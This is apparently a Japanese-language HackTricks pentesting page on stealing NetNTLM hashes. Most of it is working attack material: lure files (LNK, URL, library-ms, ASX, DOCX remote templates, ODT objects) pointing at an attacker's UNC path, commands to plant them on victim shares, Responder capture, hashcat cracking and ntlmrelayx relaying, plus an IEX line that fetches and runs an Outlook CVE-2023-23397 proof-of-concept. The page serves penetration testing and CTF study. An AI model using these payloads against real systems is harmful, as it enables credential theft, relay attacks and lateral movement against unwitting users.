# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>NTLM認証情報を盗み取れる場所

{{#include ../../banners/hacktricks-training.md}}

**[https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/)からMicrosoft Wordファイルをオンラインでダウンロードする方法から、NTLM漏えいの情報源まで、優れたアイデアをすべて確認しましょう: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md と [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>書き込み可能なSMB共有＋エクスプローラーを誘発するUNC誘導ファイル（ntlm_theft/SCF/LNK/library-ms/desktop.ini）

ユーザーやスケジュール済みジョブがエクスプローラーで参照する共有に**書き込める**場合は、メタデータが自分のUNC（例: `\\ATTACKER\share`）を指すファイルを配置します。フォルダーを表示すると**暗黙のSMB認証**が発生し、リスナーに**NetNTLMv2**が漏えいします。<sup>[[1]](#references)</sup>

1. **誘導ファイルを生成**（SCF/URL/LNK/library-ms/desktop.ini/Office/RTFなどに対応）

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **書き込み可能な共有に配置**（被害者が開くフォルダーならどこでも可）:

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **待ち受けてクラック**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windowsは複数のファイルに同時にアクセスする場合があります。エクスプローラーでプレビューされるものは、クリック不要で`BROWSE TO FOLDER`するだけで発動します。

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Windows Media Playerのプレイリスト（.ASX/.WAX）

制御下にあるWindows Media Playerのプレイリストを対象者に開かせる、またはプレビューさせることができれば、エントリをUNCパスに指定してNet‑NTLMv2を漏えいさせられます。WMPは参照先のメディアをSMB経由で取得しようとし、暗黙的に認証します。<sup>[[3]](#references)[[4]](#references)</sup>

ペイロードの例:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

収集とクラックの手順:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>ZIPに埋め込まれた.library-msによるNTLM漏えい（CVE-2025-24071/24055）

Windowsエクスプローラーは、ZIPアーカイブ内から直接開かれた.library-msファイルを安全でない方法で処理します。ライブラリ定義がリモートUNCパス（例: \\attacker\share）を指している場合、ZIP内の.library-msを表示または起動するだけで、エクスプローラーがUNCを列挙し、攻撃者にNTLM認証情報を送信します。これによりNetNTLMv2が取得でき、オフラインでクラックしたり、中継したりできる可能性があります。<sup>[[2]](#references)</sup>

攻撃者のUNCを指す最小構成の.library-ms

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

実行手順
- 上記のXMLを使って.library-msファイルを作成します（IPアドレスまたはホスト名を設定してください）。
- ZIPに圧縮して（Windowsでは「送る」→「圧縮 (zip 形式) フォルダー」）、対象者に渡します。
- NTLM取得用リスナーを起動し、被害者がZIP内の.library-msを開くのを待ちます。


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Outlookの予定表リマインダーのサウンドパス（CVE-2023-23397）– ゼロクリックでNet‑NTLMv2が漏えい

Windows版Microsoft Outlookは、予定表アイテムの拡張MAPIプロパティPidLidReminderFileParameterを処理していました。このプロパティがUNCパス（例: \\attacker\share\alert.wav）を指している場合、リマインダーが起動するとOutlookはSMB共有に接続し、クリックなしでユーザーのNet‑NTLMv2を漏えいさせていました。これは2023年3月14日に修正されましたが、レガシー環境や未対策の環境、過去のインシデント対応においては、依然として非常に重要です。<sup>[[5]](#references)</sup>

PowerShell（Outlook COM）を使った簡単な悪用方法：

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

リスナー側：

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

説明
- 被害者側で、リマインダーが作動するときにWindows版Outlookが起動していればよいだけです。
- 漏えいするのはNet‑NTLMv2で、オフラインでのクラッキングやリレーに利用できます（Pass-the-Hashには利用できません）。


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>.LNK/.URLのアイコンを利用したゼロクリックNTLM漏えい（CVE‑2025‑50154 – CVE‑2025‑24054の回避）

Windows Explorerはショートカットのアイコンを自動的に表示します。最近の調査では、UNCアイコンショートカットに対するMicrosoftの2025年4月のパッチ適用後も、ショートカットのリンク先をUNCパス上に置き、アイコンをローカルに置くことで、クリックなしにNTLM認証を誘発できることが明らかになりました（パッチ回避としてCVE‑2025‑50154が割り当てられています）。フォルダーを表示するだけで、Explorerがリモートのリンク先からメタデータを取得し、攻撃者のSMBサーバーにNTLMを送信します。<sup>[[6]](#references)</sup>

最小限のインターネットショートカットペイロード（.url）：

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

PowerShellを使ったプログラムショートカットのペイロード（.lnk）：

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

配布方法の案
- ショートカットをZIPに入れ、被害者に中身を閲覧させます。
- 被害者が開く書き込み可能な共有フォルダーにショートカットを配置します。
- 同じフォルダー内に、誘導用の別ファイルも配置し、Explorerにアイテムをプレビューさせます。

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>ExtraDataのアイコンパスを介した、クリック不要の.LNK NTLM漏えい（CVE‑2026‑25185）

Windowsは、実行時だけでなく、**表示／プレビュー**（アイコンの描画）時にも`.lnk`のメタデータを読み込みます。CVE‑2026‑25185では、**ExtraData**ブロックによってシェルがアイコンパスを解決し、**読み込み中**にファイルシステムへアクセスする解析経路が示されています。パスがリモートの場合、外向きにNTLMが送信されます。

主な発火条件（`CShellLink::_LoadFromStream`で確認）：
- ExtraDataに**DARWIN_PROPS**（`0xa0000006`）を含めます（アイコン更新ルーチンを実行するための条件）。
- **ICON_ENVIRONMENT_PROPS**（`0xa0000007`）を含め、**TargetUnicode**に値を設定します。
- ローダーは`TargetUnicode`内の環境変数を展開し、展開後のパスに対して`PathFileExistsW`を呼び出します。

`TargetUnicode`がUNCパス（例：`\\attacker\share\icon.ico`）に解決される場合、そのショートカットを含むフォルダーを**表示するだけで**、外向きの認証が発生します。同じ読み込み経路は**インデックス作成**や**ウイルス対策ソフトのスキャン**でも実行されるため、クリック不要の漏えいが現実的に起こり得ます。<sup>[[7]](#references)</sup>

これらの構造をWindows GUIを使わずに構築・検査するための調査用ツール（パーサー／ジェネレーター／UI）は、**LnkMeMaybe**プロジェクトで利用できます。<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>`davclnt.dll,DavSetCookie`によるWebDAV認証の強制／資格情報の検証

ネイティブの**WebDAVクライアント**を悪用すると、現在のログオンセッションに任意の**HTTP/WebDAV**エンドポイントへの認証を強制できます。

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

これが有効な理由：
- **攻撃者が制御するWebDAVサーバー**に対しては、独自のクライアントを配置せずに**HTTP経由のNTLM**を発生させられます。
- **内部ホスト**に対しては、横展開を開始する前に**窃取した認証情報がどこで受け入れられるかを検証**する目立たない方法です。<sup>[[9]](#references)</sup>
- **SMBの送信通信がフィルタリングされている**一方で**HTTP/WebDAV**には到達できる場合、このコマンドは有効な代替手段です。

運用上の注意:
- 送信元ホストで**WebClient**サービスが実行されている必要があります。
- `rundll32.exe`は`davclnt.dll`を読み込み、**現在のユーザーの認証情報**を使ってWindowsにWebDAV認証を処理させます。<sup>[[10]](#references)</sup>
- 自分が制御するインフラを指定する場合は、次のようなNTLM対応のHTTPリスナー／リレーを使用してください。

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

検知の観点では、多数の内部システムに対する`rundll32.exe davclnt.dll,DavSetCookie`の反復実行は、通常のユーザー行動ではなく、**認証情報の検証／スプレー型の横展開に向けた準備**を強く示唆します。<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>WebDAV NTLM強制に使うリモート通知URI

アプリケーションがリモート設定されたポップアップまたはWebビューのアドレスを参照する場合、`file://`アドレスによって、**ドキュメントを開いたり実行可能なペイロードを使ったりせずに**外向き認証を強制できます。AOMEIの事例では、1ピクセルの通知がリモートの`DavWWWRoot` WebDAVパスを参照していました。Windowsはそのアドレスへの統合認証を試み、NetNTLMv2チャレンジ・レスポンスが露出しました。トリガーとなったのはポップアップの表示ではなくURIの参照です。ただし、アプリケーションのURIハンドラー、[Windows WebClientの動作](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution)、および外向き認証ポリシーにも依存します。<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

前述のコマンドベースの強制とは異なり、この手法では[ソフトウェアの通知設定](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger)を制御する必要があります。1ピクセルのウィンドウと高い優先度は、目立たない通知でもクライアントにURIを参照させられることを示しています。<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>Officeのリモートテンプレート注入（.docx/.dotm）によるNTLMの強制

Office文書は外部テンプレートを参照できます。添付テンプレートをUNCパスに設定すると、文書を開いたときにSMB認証が行われます。

最小限のDOCXリレーションシップ変更（word/内）：

1) word/settings.xmlを編集して、添付テンプレートの参照を追加します。

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) word/_rels/settings.xml.relsを編集し、rId1337をUNCに指定します：

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) .docxに再パッケージして渡します。SMBキャプチャリスナーを起動し、開かれるのを待ちます。

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>SMB認証用のODT外部オブジェクト

ドキュメントのアップロード経路が`.odt`を受け付ける一方、対象がOfficeの`.docx`ファイルを開かない場合は、Officeテンプレートの代わりにOpenDocument外部オブジェクトを使います。Metasploitの`auxiliary/fileformat/odt_badodt`は、以下のような読み込み時の`draw:object`参照を含む`content.xml`を備えたODTを生成します。`LHOST`をSMBリスナーに設定し、許可されたワークフローでODTをアップロードします。ユーザーまたはドキュメント処理プログラムが開いたときに、送信されるNetNTLMv2応答をキャプチャします。ファイル名の拡張子チェックでは埋め込みURLは検査されません。また、対象の受信NTLM制限が送信認証を必ずしも防ぐとは限りません。<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

キャプチャ後のNTLMリレーや悪用に関するアイデアは、こちらを参照してください：

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>参考資料
- [1] [HTB: Breach – 書き込み可能な共有フォルダーへの誘導 + Responderによるキャプチャ → NetNTLMv2のクラック → svc_mssqlのKerberoast](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – ZIPの.library‑msによる認証情報漏えい（CVE‑2025‑24071/24055）→ GenericWrite → AD CS ESC16でDAを取得（0xdf）](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — WMPのNTLM漏えい → NTFSジャンクションでwebrootにRCE → FullPowers + GodPotatoでSYSTEM権限を取得](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5つのNTLM脆弱性：Microsoftにおける未修正の権限昇格の脅威](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – MicrosoftがOutlookの権限昇格（CVE‑2023‑23397）を緩和し、PidLidReminderFileParameterを介したNTLM漏えいを解説](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – ゼロクリックでNTLM認証を実行：Microsoftセキュリティパッチの回避（CVE‑2025‑50154）](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe：CVE‑2026‑25185の分析](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [TrustedSecのLnkMeMaybeツール](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – ITサポートからの電話：Teamsからドメイン侵害に至るModeloRATキャンペーンの分析](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – davclnt.hヘッダー](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Windows Rundll32のWebDAVリクエスト](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - NetNTLMハッシュ窃取に役立つ場所](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — ODT外部オブジェクトによるNTLMキャプチャ](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group and Mandiant – 一時的なサプライチェーン改ざんの調査](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
